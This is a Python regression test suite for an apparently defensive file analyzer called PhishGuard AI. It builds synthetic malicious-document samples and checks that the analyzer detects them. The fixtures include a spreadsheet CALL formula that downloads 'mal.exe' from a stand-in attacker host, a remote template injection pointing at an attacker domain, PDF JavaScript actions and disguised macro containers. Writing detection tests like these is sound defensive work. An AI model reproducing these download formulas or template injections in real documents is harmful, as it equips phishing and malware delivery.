import io
import os
import struct
import zipfile
import sqlite3
import unittest.mock
from PIL import Image
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool

from app.core.database import Base
from app.models.analysis import Analysis
from app.services.file_analyzer import analyze_file_content

# -----------------------------------------------------------------------------
# SAFEGUARD: Isolated In-Memory SQLite Database Configuration
#
# All API invocations use dependency override routing to an in-memory database.
# Zero test records will touch the production SQLite database (`backend/phishguard.db`).
# -----------------------------------------------------------------------------
TEST_DATABASE_URL = "sqlite:///:memory:"
test_engine = create_engine(
    TEST_DATABASE_URL,
    connect_args={"check_same_thread": False},
    poolclass=StaticPool,
)
TestingSessionLocal = sessionmaker(autocommit=False, autoflush=False, bind=test_engine)
Base.metadata.create_all(bind=test_engine)

def get_test_db():
    db = TestingSessionLocal()
    try:
        yield db
    finally:
        db.close()

# -----------------------------------------------------------------------------
# Synthetic In-Memory Payload Generators (Zero Disk I/O, Zero Malicious Code)
# -----------------------------------------------------------------------------

def make_pdf_with_javascript() -> bytes:
    """PDF containing /JavaScript and /JS lexical action tokens."""
    return (
        b"%PDF-1.7\n"
        b"1 0 obj\n"
        b"<< /Type /Catalog /Pages 2 0 R /Names << /JavaScript 3 0 R >> >>\n"
        b"endobj\n"
        b"2 0 obj\n"
        b"<< /Type /Pages /Count 0 >>\n"
        b"endobj\n"
        b"3 0 obj\n"
        b"<< /Type /Action /S /JavaScript /JS (app.alert('Phishing payload');) >>\n"
        b"endobj\n"
        b"trailer\n"
        b"<< /Root 1 0 R >>\n"
        b"%%EOF\n"
    )

def make_pdf_with_embedded_files() -> bytes:
    """PDF containing /EmbeddedFiles, /Filespec, and /EF package dictionary tokens."""
    return (
        b"%PDF-1.7\n"
        b"1 0 obj\n"
        b"<< /Type /Catalog /Pages 2 0 R /Names << /EmbeddedFiles 3 0 R >> >>\n"
        b"endobj\n"
        b"2 0 obj\n"
        b"<< /Type /Pages /Count 0 >>\n"
        b"endobj\n"
        b"3 0 obj\n"
        b"<< /Names [(secondary_payload.bin) 4 0 R] >>\n"
        b"endobj\n"
        b"4 0 obj\n"
        b"<< /Type /Filespec /EF << /F 5 0 R >> >>\n"
        b"endobj\n"
        b"trailer\n"
        b"<< /Root 1 0 R >>\n"
        b"%%EOF\n"
    )

def make_pdf_with_suspicious_uri() -> bytes:
    """PDF containing /URI hyperlink directing to a raw IP destination."""
    return (
        b"%PDF-1.7\n"
        b"1 0 obj\n"
        b"<< /Type /Catalog /Pages 2 0 R >>\n"
        b"endobj\n"
        b"2 0 obj\n"
        b"<< /Type /Pages /Count 0 >>\n"
        b"endobj\n"
        b"3 0 obj\n"
        b"<< /Type /Action /S /URI /URI (http://198.51.100.25/login) >>\n"
        b"endobj\n"
        b"trailer\n"
        b"<< /Root 1 0 R >>\n"
        b"%%EOF\n"
    )

def make_pdf_with_encryption() -> bytes:
    """PDF containing an /Encrypt object dictionary."""
    return (
        b"%PDF-1.7\n"
        b"1 0 obj\n"
        b"<< /Type /Catalog /Pages 2 0 R >>\n"
        b"endobj\n"
        b"2 0 obj\n"
        b"<< /Type /Pages /Count 0 >>\n"
        b"endobj\n"
        b"3 0 obj\n"
        b"<< /Filter /Standard /V 2 /R 3 /O (password_hash) /U (user_hash) /P -4 >>\n"
        b"endobj\n"
        b"trailer\n"
        b"<< /Root 1 0 R /Encrypt 3 0 R >>\n"
        b"%%EOF\n"
    )

def make_docx_with_embedded_ole() -> bytes:
    """DOCX container packaging embedded binary objects under word/embeddings/."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("word/document.xml", '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Document with OLE</w:t></w:r></w:p></w:body></w:document>')
        z.writestr("word/embeddings/oleObject1.bin", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 32)
    return buf.getvalue()

def make_docx_with_raw_ip_rel() -> bytes:
    """DOCX container specifying external relationship targeting a raw IP address."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("word/document.xml", '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Document</w:t></w:r></w:p></w:body></w:document>')
        z.writestr("word/_rels/document.xml.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="http://198.51.100.50/landing" TargetMode="External"/></Relationships>')
    return buf.getvalue()

def make_docm_with_template_injection() -> bytes:
    """DOCM container specifying an external attachedTemplate reference."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("word/document.xml", '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Macro Document</w:t></w:r></w:p></w:body></w:document>')
        z.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 32)
        z.writestr("word/_rels/document.xml.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://attacker-controlled.com/payload.dotm" TargetMode="External"/></Relationships>')
    return buf.getvalue()

def make_docm_with_embedded_ole() -> bytes:
    """DOCM container packaging embedded binary objects under word/embeddings/."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("word/document.xml", '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Macro Document with OLE</w:t></w:r></w:p></w:body></w:document>')
        z.writestr("word/vbaProject.bin", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 32)
        z.writestr("word/embeddings/oleObject1.bin", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 32)
    return buf.getvalue()

def make_xlsx_with_disguised_macro() -> bytes:
    """Standard .xlsx spreadsheet disguising a compiled VBA project (xl/vbaProject.bin)."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("xl/workbook.xml", '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>')
        z.writestr("xl/worksheets/sheet1.xml", '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><v>Payroll</v></c></row></sheetData></worksheet>')
        z.writestr("xl/vbaProject.bin", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 32)
    return buf.getvalue()

def make_xlsx_with_hidden_sheet() -> bytes:
    """XLSX spreadsheet defining a hidden worksheet in xl/workbook.xml."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("xl/workbook.xml", '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/><sheet name="StagedPayload" sheetId="2" state="hidden" r:id="rId2"/></sheets></workbook>')
        z.writestr("xl/worksheets/sheet1.xml", '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><v>Public Data</v></c></row></sheetData></worksheet>')
        z.writestr("xl/worksheets/sheet2.xml", '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><v>Hidden Data</v></c></row></sheetData></worksheet>')
    return buf.getvalue()

def make_xlsx_with_external_links() -> bytes:
    """XLSX spreadsheet containing external relationship targets in xl/_rels/."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("xl/workbook.xml", '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>')
        z.writestr("xl/worksheets/sheet1.xml", '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><v>Data</v></c></row></sheetData></worksheet>')
        z.writestr("xl/_rels/workbook.xml.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLink" Target="http://external-data-feed.com/live.xlsx" TargetMode="External"/></Relationships>')
    return buf.getvalue()

def make_xlsx_with_call_formula() -> bytes:
    """XLSX spreadsheet containing arbitrary execution formula (=CALL)."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("xl/workbook.xml", '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>')
        z.writestr("xl/worksheets/sheet1.xml", '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><f>CALL("urlmon","URLDownloadToFileA","JJCCJJ",0,"http://attacker.com/mal.exe","c:\\mal.exe",0,0)</f></c></row></sheetData></worksheet>')
    return buf.getvalue()

def make_png_with_trailing_payload() -> bytes:
    """PNG image with 64 appended trailing payload bytes after the IEND chunk."""
    img = Image.new("RGB", (16, 16), color=(40, 80, 120))
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    clean_bytes = buf.getvalue()
    return clean_bytes + b"\x50\x4b\x03\x04" + b"HIDDEN_STEGANOGRAPHY_PAYLOAD_" * 3

def make_jpg_with_trailing_payload() -> bytes:
    """JPEG image with 64 appended trailing payload bytes after the \xff\xd9 EOI marker."""
    img = Image.new("RGB", (16, 16), color=(120, 80, 40))
    buf = io.BytesIO()
    img.save(buf, format="JPEG")
    clean_bytes = buf.getvalue()
    return clean_bytes + b"\x50\x4b\x03\x04" + b"HIDDEN_TRAILING_PAYLOAD_DATA" * 3

def make_zip_with_executable() -> bytes:
    """ZIP archive packaging a standalone executable binary entry."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("system_patch.exe", b"MZ\x90\x00" + b"\x00" * 32)
    return buf.getvalue()

def make_zip_with_double_extension() -> bytes:
    """ZIP archive packaging a deceptive double extension file entry."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("Quarterly_Report.pdf.exe", b"MZ\x90\x00" + b"\x00" * 32)
    return buf.getvalue()

def make_zip_with_encrypted_entry() -> bytes:
    """ZIP archive packaging a password-protected / encrypted file entry.
    
    Synthetically constructs a valid ZIP container and explicitly sets bit 0 (0x1: encrypted)
    in both the Local File Header and Central Directory Header.
    """
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as z:
        z.writestr("confidential_data.txt", b"Simulated encrypted payload content.")
    raw = bytearray(buf.getvalue())

    # 1. Patch Local File Header (PK\x03\x04): General Purpose Bit Flag at offset 6 (2 bytes, little-endian)
    loc_pos = raw.find(b"PK\x03\x04")
    if loc_pos != -1:
        loc_flag = struct.unpack_from("<H", raw, loc_pos + 6)[0] | 0x01
        struct.pack_into("<H", raw, loc_pos + 6, loc_flag)

    # 2. Patch Central Directory Header (PK\x01\x02): General Purpose Bit Flag at offset 8 (2 bytes, little-endian)
    cd_pos = raw.find(b"PK\x01\x02")
    if cd_pos != -1:
        cd_flag = struct.unpack_from("<H", raw, cd_pos + 8)[0] | 0x01
        struct.pack_into("<H", raw, cd_pos + 8, cd_flag)

    out_bytes = bytes(raw)

    # Verification assertion: Confirm that Python's zipfile reader parses flag_bits & 0x1 == 1
    with zipfile.ZipFile(io.BytesIO(out_bytes), "r") as verify_zf:
        infos = verify_zf.infolist()
        assert len(infos) > 0, "Failed to create entries in synthetic encrypted ZIP"
        assert (infos[0].flag_bits & 0x1) == 1, (
            f"Verification failed: Expected flag_bits bit 0 set, got {bin(infos[0].flag_bits)}"
        )

    return out_bytes

def make_zip_with_excessive_entries() -> bytes:
    """ZIP archive packaging 501 file entries to trigger excessive entry count DoS protection."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as z:
        for i in range(501):
            z.writestr(f"item_{i}.txt", b"x")
    return buf.getvalue()


# -----------------------------------------------------------------------------
# Main Focused Regression Test Suite Execution
# -----------------------------------------------------------------------------

def run_coverage_focus_tests():
    print("=" * 74)
    print("PHISHGUARD AI - UNIVERSAL FILE ANALYZER FULL COVERAGE REGRESSION SUITE")
    print("=" * 74)

    # Safeguard Check: Dynamically capture production database record count
    db_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "phishguard.db")
    db_uri = f"file:{db_path.replace(os.sep, '/')}?mode=ro"
    con = sqlite3.connect(db_uri, uri=True)
    initial_prod_count = con.cursor().execute("SELECT count(*) FROM analyses").fetchone()[0]
    con.close()
    print(f"[SAFEGUARD] Production database record count before tests: {initial_prod_count}")

    # Mock Outbound Network and Host Subprocess Calls
    def blocked_network_call(*args, **kwargs):
        raise AssertionError("SECURITY VIOLATION: File analyzer attempted an outbound network connection!")

    def blocked_execution_call(*args, **kwargs):
        raise AssertionError("SECURITY VIOLATION: File analyzer attempted to execute a process or subprocess!")

    results = []

    try:
        # Call synchronous analyze_file_content directly and persist Analysis records
        # using an isolated in-memory SQLite Session (zero asyncio/TestClient portal).
        with TestingSessionLocal() as db:
            scenarios = [
                # 1. PDF: JavaScript Detection
                (
                    "Scenario 1: PDF Embedded JavaScript Action",
                    "invoice_script.pdf",
                    make_pdf_with_javascript(),
                    "application/pdf",
                    lambda d: any("Embedded PDF JavaScript Action" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'Embedded PDF JavaScript Action (/JavaScript)' indicator"
                ),
                # 2. PDF: Embedded Files Detection
                (
                    "Scenario 2: PDF Embedded File Attachments",
                    "smuggled_attachment.pdf",
                    make_pdf_with_embedded_files(),
                    "application/pdf",
                    lambda d: any("Embedded File Attachments" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'Embedded File Attachments (/EmbeddedFiles)' indicator"
                ),
                # 3. PDF: Suspicious Hyperlink Destination
                (
                    "Scenario 3: PDF Suspicious Hyperlink (Raw IP)",
                    "phish_link.pdf",
                    make_pdf_with_suspicious_uri(),
                    "application/pdf",
                    lambda d: any("High-Risk Embedded Hyperlink Destination" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'High-Risk Embedded Hyperlink Destination' indicator"
                ),
                # 4. PDF: Encrypted Object Detection
                (
                    "Scenario 4: PDF Password / Encrypted Object",
                    "encrypted_vault.pdf",
                    make_pdf_with_encryption(),
                    "application/pdf",
                    lambda d: any("Encrypted / Password-Protected PDF Object" in ind["name"] for ind in d.get("detected_indicators", [])) and d.get("metadata", {}).get("format_specific_metadata", {}).get("encrypted") is True,
                    "Expected 'Encrypted / Password-Protected PDF Object' indicator and metadata encrypted=True"
                ),
                # 5. DOCX: Embedded OLE Objects
                (
                    "Scenario 5: DOCX Embedded OLE Objects",
                    "contract_ole.docx",
                    make_docx_with_embedded_ole(),
                    "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
                    lambda d: any("Embedded OLE / Binary Package Objects" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'Embedded OLE / Binary Package Objects' indicator"
                ),
                # 6. DOCX: External Raw IP Relationship
                (
                    "Scenario 6: DOCX External Raw IP Relationship",
                    "external_ip.docx",
                    make_docx_with_raw_ip_rel(),
                    "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
                    lambda d: any("External Relationship Targeting Raw IP Address" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'External Relationship Targeting Raw IP Address' indicator"
                ),
                # 7. DOCM: Remote Template Injection
                (
                    "Scenario 7: DOCM Remote Template Injection",
                    "macro_template.docm",
                    make_docm_with_template_injection(),
                    "application/vnd.ms-word.document.macroEnabled.12",
                    lambda d: any("Remote Template Injection Reference" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'Remote Template Injection Reference' indicator"
                ),
                # 8. DOCM: Embedded OLE Objects
                (
                    "Scenario 8: DOCM Embedded OLE Objects",
                    "macro_ole.docm",
                    make_docm_with_embedded_ole(),
                    "application/vnd.ms-word.document.macroEnabled.12",
                    lambda d: any("Embedded OLE / Binary Package Objects" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'Embedded OLE / Binary Package Objects' indicator"
                ),
                # 9. XLSX: Disguised Macro Project
                (
                    "Scenario 9: XLSX Disguised Macro Project",
                    "quarterly_financials.xlsx",
                    make_xlsx_with_disguised_macro(),
                    "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                    lambda d: any("Disguised Macro Project in Standard .xlsx" in ind["name"] for ind in d.get("detected_indicators", [])) and d.get("risk_level") == "Critical",
                    "Expected 'Disguised Macro Project in Standard .xlsx' indicator with Critical risk level"
                ),
                # 10. XLSX: Hidden Sheet Detection
                (
                    "Scenario 10: XLSX Hidden Spreadsheet Worksheets",
                    "hidden_sheet_audit.xlsx",
                    make_xlsx_with_hidden_sheet(),
                    "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                    lambda d: any("Hidden Spreadsheet Worksheets" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'Hidden Spreadsheet Worksheets' indicator"
                ),
                # 11. XLSX: External Workbook Links
                (
                    "Scenario 11: XLSX External Workbook Relationships",
                    "linked_workbook.xlsx",
                    make_xlsx_with_external_links(),
                    "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                    lambda d: any("External Workbook Relationship Targets" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'External Workbook Relationship Targets' indicator"
                ),
                # 12. XLSX: Arbitrary Execution Formula
                (
                    "Scenario 12: XLSX Arbitrary Execution Formula (CALL/EXEC/DDE)",
                    "formula_rce.xlsx",
                    make_xlsx_with_call_formula(),
                    "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                    lambda d: any("Arbitrary Execution Spreadsheet Formulas" in ind["name"] for ind in d.get("detected_indicators", [])) and d.get("risk_level") in ("High", "Critical"),
                    "Expected 'Arbitrary Execution Spreadsheet Formulas' indicator with High/Critical risk"
                ),
                # 13. PNG: Trailing Appended Payload Data
                (
                    "Scenario 13: PNG Trailing Appended Payload Data",
                    "stego_image.png",
                    make_png_with_trailing_payload(),
                    "image/png",
                    lambda d: any("Unexpected Trailing Data After PNG IEND Chunk" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'Unexpected Trailing Data After PNG IEND Chunk' indicator"
                ),
                # 14. JPEG: Trailing Appended Payload Data
                (
                    "Scenario 14: JPEG Trailing Appended Payload Data",
                    "stego_photo.jpg",
                    make_jpg_with_trailing_payload(),
                    "image/jpeg",
                    lambda d: any("Unexpected Trailing Data After JPEG EOI Marker" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'Unexpected Trailing Data After JPEG EOI Marker' indicator"
                ),
                # 15. ZIP: Standalone Executable Binary
                (
                    "Scenario 15: ZIP Standalone Executable Binary Entry",
                    "software_bundle.zip",
                    make_zip_with_executable(),
                    "application/zip",
                    lambda d: any("Executable Binary or Script Inside Archive" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'Executable Binary or Script Inside Archive' indicator"
                ),
                # 16. ZIP: Deceptive Double File Extension
                (
                    "Scenario 16: ZIP Deceptive Double File Extension",
                    "document_package.zip",
                    make_zip_with_double_extension(),
                    "application/zip",
                    lambda d: any("Deceptive Double File Extension Inside Archive" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'Deceptive Double File Extension Inside Archive' indicator"
                ),
                # 17. ZIP: Password-Protected / Encrypted Entries
                (
                    "Scenario 17: ZIP Password-Protected Encrypted Entries",
                    "protected_archive.zip",
                    make_zip_with_encrypted_entry(),
                    "application/zip",
                    lambda d: any("Encrypted / Password-Protected Archive Entries" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'Encrypted / Password-Protected Archive Entries' indicator"
                ),
                # 18. ZIP: Excessive Entry Count (>500 files)
                (
                    "Scenario 18: ZIP Excessive Entry Count (DoS Protection)",
                    "massive_entries.zip",
                    make_zip_with_excessive_entries(),
                    "application/zip",
                    lambda d: any("Excessive Archive Entry Count" in ind["name"] for ind in d.get("detected_indicators", [])),
                    "Expected 'Excessive Archive Entry Count' indicator"
                ),
            ]

            print(f"\nExecuting {len(scenarios)} Focused Regression Scenarios against Synchronous Analyzer...\n")

            for idx, (title, filename, content, _mime_type, validator, failure_msg) in enumerate(scenarios, 1):
                print(f"--- [{idx}/{len(scenarios)}] {title} ---")
                with unittest.mock.patch("socket.getaddrinfo", side_effect=blocked_network_call), \
                     unittest.mock.patch("socket.create_connection", side_effect=blocked_network_call), \
                     unittest.mock.patch("http.client.HTTPConnection.connect", side_effect=blocked_network_call), \
                     unittest.mock.patch("http.client.HTTPSConnection.connect", side_effect=blocked_network_call), \
                     unittest.mock.patch("subprocess.Popen", side_effect=blocked_execution_call), \
                     unittest.mock.patch("os.system", side_effect=blocked_execution_call):
                    results_dict = analyze_file_content(file_bytes=content, filename=filename)

                db_indicators = [
                    f"[{ind.category}] {ind.name} [{ind.severity}]: {ind.explanation}" + (f" (Evidence: '{ind.evidence}')" if ind.evidence else "")
                    for ind in results_dict["detected_indicators"]
                ]
                input_summary = (
                    f"Static inspection of file '{results_dict['name']}' ({results_dict['metadata'].detected_format}, "
                    f"{results_dict['metadata'].file_size_formatted}, SHA-256: {results_dict['metadata'].sha256[:12]}...). "
                    f"Detected {len(results_dict['detected_indicators'])} indicator(s). "
                    f"Verdict: {results_dict['verdict']} ({results_dict['threat_category']})."
                )
                new_record = Analysis(
                    analysis_type="file",
                    name=results_dict["name"],
                    input_summary=input_summary,
                    risk_score=results_dict["risk_score"],
                    risk_level=results_dict["risk_level"],
                    threat_category=results_dict["threat_category"],
                    verdict=results_dict["verdict"],
                    indicators=db_indicators,
                    recommendations=results_dict["recommendations"],
                )
                db.add(new_record)
                db.commit()
                db.refresh(new_record)

                data = {
                    **results_dict,
                    "metadata": results_dict["metadata"].model_dump(),
                    "detected_indicators": [ind.model_dump() for ind in results_dict["detected_indicators"]],
                }
                is_valid = validator(data)
                score = data.get("risk_score")
                verdict = data.get("verdict")
                level = data.get("risk_level")
                indicator_names = [ind["name"] for ind in data.get("detected_indicators", [])]

                if is_valid:
                    print(f"PASS: Score: {score} | Risk Level: {level} | Verdict: '{verdict}'")
                    print(f"Detected Indicators ({len(indicator_names)}): {indicator_names}")
                    results.append((title, "PASS", f"Score: {score}, Level: {level}"))
                else:
                    print(f"FAIL: {failure_msg}")
                    print(f"Actual indicators returned: {indicator_names}")
                    results.append((title, "FAIL", failure_msg))
                    assert is_valid, f"Validation failed for {title}: {failure_msg}. Actual indicators: {indicator_names}"

    finally:
        # Safeguard Check: ALWAYS runs in finally block, even if an assertion failure occurs!
        con_final = sqlite3.connect(db_uri, uri=True)
        final_prod_count = con_final.cursor().execute("SELECT count(*) FROM analyses").fetchone()[0]
        con_final.close()
        print("\n" + "-" * 74)
        print(f"[SAFEGUARD] Production database record count after tests: {final_prod_count}")
        assert final_prod_count == initial_prod_count, (
            f"SECURITY VIOLATION: Production DB count modified! Initial: {initial_prod_count}, Final: {final_prod_count}"
        )
        print(f"[SAFEGUARD] Invariance Verified: Exactly {initial_prod_count} records preserved in production DB.")

    print("\n" + "=" * 74)
    print("REGRESSION SUITE COMPLETE - SUMMARY OF RESULTS:")
    print("=" * 74)
    passed_count = sum(1 for _, status, _ in results if status == "PASS")
    total_count = len(results)
    for title, status, summary in results:
        print(f"[{status}] {title} -> {summary}")
    print(f"\nFinal Result: {passed_count}/{total_count} SCENARIOS PASSED")
    print("=" * 74)

if __name__ == "__main__":
    run_coverage_focus_tests()
